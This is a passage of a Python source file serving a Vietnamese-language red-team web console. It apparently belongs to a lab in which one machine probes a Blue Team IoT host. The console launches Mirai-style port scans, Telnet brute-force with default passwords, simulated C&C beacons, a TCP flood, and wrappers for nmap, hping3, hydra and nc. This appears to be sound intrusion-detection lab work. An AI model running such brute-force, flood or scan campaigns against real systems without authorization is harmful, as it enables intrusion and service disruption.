        .empty {{ padding: 24px; text-align: center; color: var(--dim); font-family: var(--sans); }}
        @media (max-width: 900px) {{
            .target-bar {{ grid-template-columns: repeat(2, minmax(0, 1fr)); }}
            .grid {{ grid-template-columns: repeat(2, minmax(0, 1fr)); }}
            .kpi-strip {{ grid-template-columns: repeat(2, minmax(0, 1fr)); }}
        }}
        @media (max-width: 600px) {{
            .grid {{ grid-template-columns: 1fr; }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <header class="header">
            <div class="brand">
                <div class="mark" aria-hidden="true">
                    <svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/></svg>
                </div>
                <div>
                    <h1>Red Team · Black-Box Probe Console</h1>
                    <p>Máy 2 Red Team &middot; Probe qua LAN tới Máy 1 Blue Team &middot; Không truy cập SOC telemetry</p>
                </div>
            </div>
            <span class="badge">BLIND BLACK-BOX</span>
        </header>

        <section class="kpi-strip">
            <div class="kpi"><div class="kpi-label">Probes Sent</div><div class="kpi-val" id="k-sent">0</div></div>
            <div class="kpi"><div class="kpi-label"><span class="dot" style="background:var(--green);"></span>Allowed / Open</div><div class="kpi-val" id="k-open">0</div></div>
            <div class="kpi"><div class="kpi-label"><span class="dot" style="background:var(--red);"></span>Blocked (403 / RST)</div><div class="kpi-val" id="k-blk">0</div></div>
            <div class="kpi"><div class="kpi-label">Avg RTT</div><div class="kpi-val" id="k-rtt">-- ms</div></div>
        </section>

        <section class="target-bar">
            <div class="field">
                <label for="targetIp">IP máy 1 — Blue Team</label>
                <input type="text" id="targetIp" value="{default_target_ip}">
            </div>
            <div class="field">
                <label for="httpPort">HTTP</label>
                <input type="number" id="httpPort" value="{http_port}">
            </div>
            <div class="field">
                <label for="telnetPort">Telnet</label>
                <input type="number" id="telnetPort" value="{telnet_port}">
            </div>
            <div class="field">
                <label for="floodPort">Flood</label>
                <input type="number" id="floodPort" value="{flood_port}">
            </div>
            <div class="field">
                <label for="consoleToken">Console Token</label>
                <input type="password" id="consoleToken" placeholder="RED_CONSOLE_TOKEN" autocomplete="off">
            </div>
        </section>

        <div id="noticeBox" class="notice" role="alert"></div>

        <section class="grid">
            <div class="card">
                <div>
                    <div class="card-head"><h3>Benign HTTP User</h3><span class="tag">HTTP GET/POST</span></div>
                    <p>Gửi request hợp lệ tới cổng HTTP để kiểm chứng trạng thái cho phép (200) hoặc bị khóa (403).</p>
                </div>
                <button class="btn btn-ben" onclick="launch('benign_user', this)">Run Benign Probe</button>
            </div>
            <div class="card">
                <div>
                    <div class="card-head"><h3>Mirai TCP Port Scan</h3><span class="tag">7 Ports</span></div>
                    <p>Quét TCP thật trên 2323, 2222, 5555, 7547, 8080, 37215, 8088 để đo OPEN / RST.</p>
                </div>
                <button class="btn btn-atk" onclick="launch('mirai_port_scan', this)">Run Port Scan</button>
            </div>
            <div class="card">
                <div>
                    <div class="card-head"><h3>Okiru Router &amp; Telnet Scan</h3><span class="tag">5 Ports</span></div>
                    <p>Quét TCP thật trên 2323, 37215, 52869, 8080 và 8088; chỉ ghi nhận OPEN / RST / timeout từ máy Blue Team.</p>
                </div>
                <button class="btn btn-atk" onclick="launch('okiru_scan', this)">Run Okiru Scan</button>
            </div>
            <div class="card">
                <div>
                    <div class="card-head"><h3>Telnet Brute-Force</h3><span class="tag">TCP 2323</span></div>
                    <p>Mở 6 phiên TCP thật, đọc banner và thử mật khẩu mặc định Mirai.</p>
                </div>
                <button class="btn btn-atk" onclick="launch('mirai_bruteforce', this)">Run Brute-Force</button>
            </div>
            <div class="card">
                <div>
                    <div class="card-head"><h3>C&amp;C mô phỏng</h3><span class="tag">4444/6667/8443</span></div>
                    <p>Gửi beacon TCP qua các cổng đáng ngờ do nhóm chọn cho luật L2 và ghi nhận ACK hay TCP RST.</p>
                </div>
                <button class="btn btn-atk" onclick="launch('torii_cnc', this)">Run C&amp;C mô phỏng</button>
            </div>
            <div class="card">
                <div>
                    <div class="card-head"><h3>SYN Flood mô phỏng</h3><span class="tag">10 &times; 16 KB</span></div>
                    <p>Bắn burst TCP payload dồn dập tới cổng Flood để kiểm tra ngắt kết nối IPS.</p>
                </div>
                <button class="btn btn-atk" onclick="launch('hajime_flood', this)">Run SYN Flood mô phỏng</button>
            </div>
        </section>

        <div class="card" style="margin-top:12px;">
            <div class="card-head" style="justify-content:flex-start; gap:10px; flex-wrap:wrap;">
                <h3>Real CLI Tools (gói tin thật)</h3>
                <span class="tag">curl / nmap -sT,-sS / hping3 / hydra / nc</span>
            </div>
            <p style="margin:4px 0 8px 0;">Tự chạy công cụ cài sẵn trên máy hoặc ủy quyền qua container <code>iot-real-red</code> (hỗ trợ 172.31.99.10, LAN &amp; Radmin VPN 26.x.x.x).</p>
            <div style="display:flex; gap:8px; flex-wrap:wrap;">
                <button class="btn btn-ben" style="width:auto; padding:0 12px;" onclick="launch('cli_curl', this)">curl HTTP</button>
                <button class="btn btn-atk" style="width:auto; padding:0 12px;" onclick="launch('cli_nmap_connect', this)">nmap -sT</button>
                <button class="btn btn-atk" style="width:auto; padding:0 12px;" onclick="launch('cli_nmap_syn', this)">nmap -sS</button>
                <button class="btn btn-atk" style="width:auto; padding:0 12px;" onclick="launch('cli_hping3', this)">hping3</button>
                <button class="btn btn-atk" style="width:auto; padding:0 12px;" onclick="launch('cli_hydra_telnet', this)">hydra Telnet</button>
                <button class="btn btn-atk" style="width:auto; padding:0 12px;" onclick="launch('cli_nc_cnc', this)">nc C&amp;C</button>
            </div>
            <pre id="cliOutput" style="display:none; margin:10px 0 0 0; background:#09090b; border:1px solid #27272a; border-radius:6px; padding:10px; color:#e4e4e7; font-family:var(--mono); font-size:11.5px; white-space:pre-wrap; max-height:220px; overflow:auto;"></pre>
        </div>

        <div class="card" style="margin-top:12px; flex-direction:row; align-items:center; justify-content:space-between; flex-wrap:wrap;">
            <div>
                <div class="card-head" style="justify-content:flex-start; gap:10px;">
                    <h3>Verify Isolation</h3>
                    <span class="tag">TCP 5000</span>
                </div>
                <p style="margin:4px 0 0 0;">Xác minh Red Team không thể chạm tới cổng quản trị nội bộ :5000 trên Máy 1.</p>
            </div>
            <button class="btn" style="width:auto; padding:0 18px;" onclick="launch('verify_isolation', this)">Probe Port :5000</button>
        </div>

        <section class="log-panel">
            <div class="log-head">
                <h2>Probe History</h2>
                <span class="tag" id="probeCount">0 records</span>
            </div>
            <div class="table-wrap">
                <table>
                    <thead>
                        <tr>
                            <th>Time</th>
                            <th>Scenario</th>
                            <th>Target</th>
                            <th>Proto</th>
                            <th>Tx / Rx</th>
                            <th>RTT</th>
                            <th>Outcome</th>
                            <th>Detail</th>
                        </tr>
                    </thead>
                    <tbody id="probeBody">
                        <tr><td colspan="8" class="empty">Chưa có probe nào được gửi.</td></tr>
                    </tbody>
                </table>
            </div>
        </section>
    </div>

    <script>
        function escapeHtml(s) {{
            if (s === null || s === undefined) return '';
            return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;');
        }}
        function showNotice(msg) {{
            const el = document.getElementById('noticeBox');
            el.textContent = msg;
            el.style.display = 'block';
            setTimeout(() => {{ el.style.display = 'none'; }}, 4500);
        }}
        async function refreshHistory() {{
            const res = await fetch('/api/history');
            const rows = await res.json();
            let sent = rows.length, openCnt = 0, blkCnt = 0, rttSum = 0;
            rows.forEach(r => {{
                rttSum += Number(r.rtt_ms || 0);
                if (String(r.outcome).includes('BLOCKED')) blkCnt += 1;
                else if (String(r.outcome).includes('ALLOWED') || String(r.outcome).includes('OPEN') || String(r.outcome).includes('CONNECTED')) openCnt += 1;
            }});
            document.getElementById('k-sent').innerText = sent;
            document.getElementById('k-open').innerText = openCnt;
            document.getElementById('k-blk').innerText = blkCnt;
            document.getElementById('k-rtt').innerText = sent > 0 ? (rttSum / sent).toFixed(2) + ' ms' : '-- ms';
            document.getElementById('probeCount').innerText = sent + ' records';
            if (rows.length === 0) {{
                document.getElementById('probeBody').innerHTML = '<tr><td colspan="8" class="empty">Chưa có probe nào được gửi.</td></tr>';
                return;
            }}
            document.getElementById('probeBody').innerHTML = rows.slice(0, 40).map(r => {{
                const blk = String(r.outcome).includes('BLOCKED') || String(r.outcome).includes('EXPOSED');
                return `<tr class="${{blk ? 'row-blk' : 'row-ok'}}">
                    <td style="color:#9a9aa3;">${{escapeHtml(r.time)}}</td>
                    <td>${{escapeHtml(r.scenario)}}</td>
                    <td>${{escapeHtml(r.target)}}</td>
                    <td style="color:#9a9aa3;">${{escapeHtml(r.proto)}}</td>
                    <td style="color:#9a9aa3;">${{r.bytes_sent}} / ${{r.bytes_recv}} B</td>
                    <td>${{r.rtt_ms}} ms</td>
                    <td><span class="pill ${{blk ? 'pill-blk' : 'pill-ok'}}">${{escapeHtml(r.outcome)}}</span></td>
                    <td style="color:#9a9aa3; font-family:var(--sans);">${{escapeHtml(r.detail)}}</td>
                </tr>`;
            }}).join('');
        }}
        async function launch(scenario, btn) {{
            const tokenEl = document.getElementById('consoleToken');
            const token = tokenEl.value;
            try {{ sessionStorage.setItem('redConsoleToken', token); }} catch (e) {{}}
            if (btn) btn.disabled = true;
            try {{
                const targetIp = document.getElementById('targetIp').value.trim();
                if (!targetIp) {{
                    showNotice('Nhập IP máy 1 Blue Team trước khi chạy probe.');
                    return;
                }}
                const body = {{
                    scenario,
                    target_ip: targetIp,
                    http_port: Number(document.getElementById('httpPort').value),
                    telnet_port: Number(document.getElementById('telnetPort').value),
                    flood_port: Number(document.getElementById('floodPort').value),
                }};
                const res = await fetch('/api/launch', {{
                    method: 'POST',
                    headers: {{'Content-Type': 'application/json', 'X-Red-Console-Token': token}},
                    body: JSON.stringify(body),
                }});
                const data = await res.json().catch(() => ({{}}));
                if (!res.ok) {{
                    showNotice('HTTP ' + res.status + ' · ' + (data.message || 'Request rejected'));
                }} else if (data.cli_output !== undefined) {{
                    const outEl = document.getElementById('cliOutput');
                    if (outEl) {{
                        outEl.style.display = 'block';
                        outEl.textContent = data.cli_output || '(no output)';
                    }}
                }}
                await refreshHistory();
            }} finally {{
                if (btn) btn.disabled = false;
            }}
        }}
        try {{
            const saved = sessionStorage.getItem('redConsoleToken');
            if (saved) document.getElementById('consoleToken').value = saved;
        }} catch (e) {{}}
        refreshHistory();
    </script>
</body>
</html>"""
            raw = html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def do_POST(self):
            if self.path != "/api/launch":
                self._send_json({"status": "error", "message": "Endpoint not found"}, status=404)
                return
            # /api/launch is gated by RED_CONSOLE_TOKEN (ponytail round-2 #8):
            # fail closed when the env token is unset/empty or the header is
            # missing/mismatched. Uses a red-console-specific token/header
            # (NOT the SOC token) so the black-box module stays isolated.
            expected_token = os.environ.get("RED_CONSOLE_TOKEN", "")
            provided_token = self.headers.get("X-Red-Console-Token", "")
            if (
                not expected_token
                or not provided_token
                or not hmac.compare_digest(str(provided_token), expected_token)
            ):
                self._send_json(
                    {"status": "error", "message": "Forbidden: missing or invalid X-Red-Console-Token"},
                    status=403,
                )
                return
            try:
                length = int(self.headers.get("Content-Length", "0"))
            except (ValueError, TypeError):
                self._send_json({"status": "error", "message": "Invalid Content-Length"}, status=400)
                return
            if length < 0:
                self._send_json({"status": "error", "message": "Negative Content-Length"}, status=400)
                return
            if length > MAX_BODY_BYTES:
                self._send_json({"status": "error", "message": "Payload Too Large"}, status=413)
                return
            try:
                body = json.loads(self.rfile.read(length).decode("utf-8")) if length > 0 else {}
            except Exception:
                self._send_json({"status": "error", "message": "Invalid JSON"}, status=400)
                return
            if not isinstance(body, dict):
                self._send_json({"status": "error", "message": "JSON object required"}, status=400)
                return

            cli_output = None
            try:
                target_ip = validate_target_ip(str(body.get("target_ip", default_target_ip)))
                scenario = str(body.get("scenario", "mirai_port_scan"))
                hp = _parse_port(body.get("http_port", http_port))
                tp = _parse_port(body.get("telnet_port", telnet_port))
                fp = _parse_port(body.get("flood_port", flood_port))
                if scenario in CLI_SCENARIOS:
                    results, cli_output = run_cli_tool(scenario, target_ip, http_port=hp, telnet_port=tp)
                else:
                    results = run_scenario(scenario, target_ip, http_port=hp, telnet_port=tp, flood_port=fp)
            except ValueError as exc:
                self._send_json({"status": "error", "message": str(exc), "results": []}, status=400)
                return
            except Exception as exc:
                self._send_json({"status": "error", "message": str(exc), "results": []}, status=500)
                return

            resp_payload = {"status": "ok", "results": results}
            if cli_output is not None:
                resp_payload["cli_output"] = cli_output
            self._send_json(resp_payload, status=200)

    return RedTeamBlackBoxHandler


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Red Team Strict Black-Box IoT Attack Console (100% Standalone)"
    )
    parser.add_argument("--host", type=str, default="127.0.0.1", help="Host web console Red Team (mặc định: 127.0.0.1)")
    parser.add_argument("--port", type=_parse_port, default=DEFAULT_CONSOLE_PORT, help="Cổng web console Red Team (mặc định: 9091)")
    parser.add_argument(
        "--target-ip",
        type=str,
        default=os.environ.get("RED_TARGET_IP", DEFAULT_TARGET_IP),
        help="IP thiết bị IoT mục tiêu (mặc định: RED_TARGET_IP hoặc 127.0.0.1)",
    )
    parser.add_argument("--http-port", type=_parse_port, default=DEFAULT_HTTP_PORT, help="Cổng HTTP IoT mục tiêu (mặc định: 8088)")
    parser.add_argument("--telnet-port", type=_parse_port, default=DEFAULT_TELNET_PORT, help="Cổng Telnet IoT mục tiêu (mặc định: 2323)")
    parser.add_argument("--flood-port", type=_parse_port, default=DEFAULT_FLOOD_PORT, help="Cổng TCP flood mục tiêu (mặc định: 8080)")
    parser.add_argument("--auto-campaign", action="store_true", help="Chạy tự động toàn bộ chiến dịch Black-Box qua CLI")
    args = parser.parse_args()

    target_ip = validate_target_ip(args.target_ip)

    if args.auto_campaign:
        print("=" * 78)
        print(" RED TEAM STRICT BLACK-BOX AUTO CAMPAIGN (PURE TCP/HTTP PROBES)")
        print(f" - Target IoT IP : {target_ip} (HTTP:{args.http_port}, Telnet:{args.telnet_port}, Flood:{args.flood_port})")
        print("=" * 78)
        for sc in (
            "verify_isolation",
            "benign_user",
            "mirai_port_scan",
            "mirai_bruteforce",
            "torii_cnc",
            "hajime_flood",
            "okiru_scan",
        ):
            print(f"\n>>> Campaign: {sc}")
            rows = run_scenario(
                sc,
                target_ip,
                http_port=args.http_port,
                telnet_port=args.telnet_port,
                flood_port=args.flood_port,
            )
            for r in rows:
                print(
                    f"   [{r['time']}] {r['proto']:10s} {r['target']:24s} -> "
                    f"{r['outcome']:25s} ({r['rtt_ms']} ms) | {r['detail']}"
                )
        sys.exit(0)

    print("=" * 72)
    print(" RED TEAM // STRICT BLACK-BOX IoT ATTACK CONSOLE (STANDALONE)")
    print(f" - Web Console   : http://{args.host}:{args.port}")
    print(f" - Target IoT IP : {target_ip}")
    print("=" * 72)

    handler_cls = _build_handler(target_ip, args.http_port, args.telnet_port, args.flood_port)
    server = _BoundedThreadingHTTPServer((args.host, args.port), handler_cls)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Đang tắt Red Team Black-Box Console...")
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
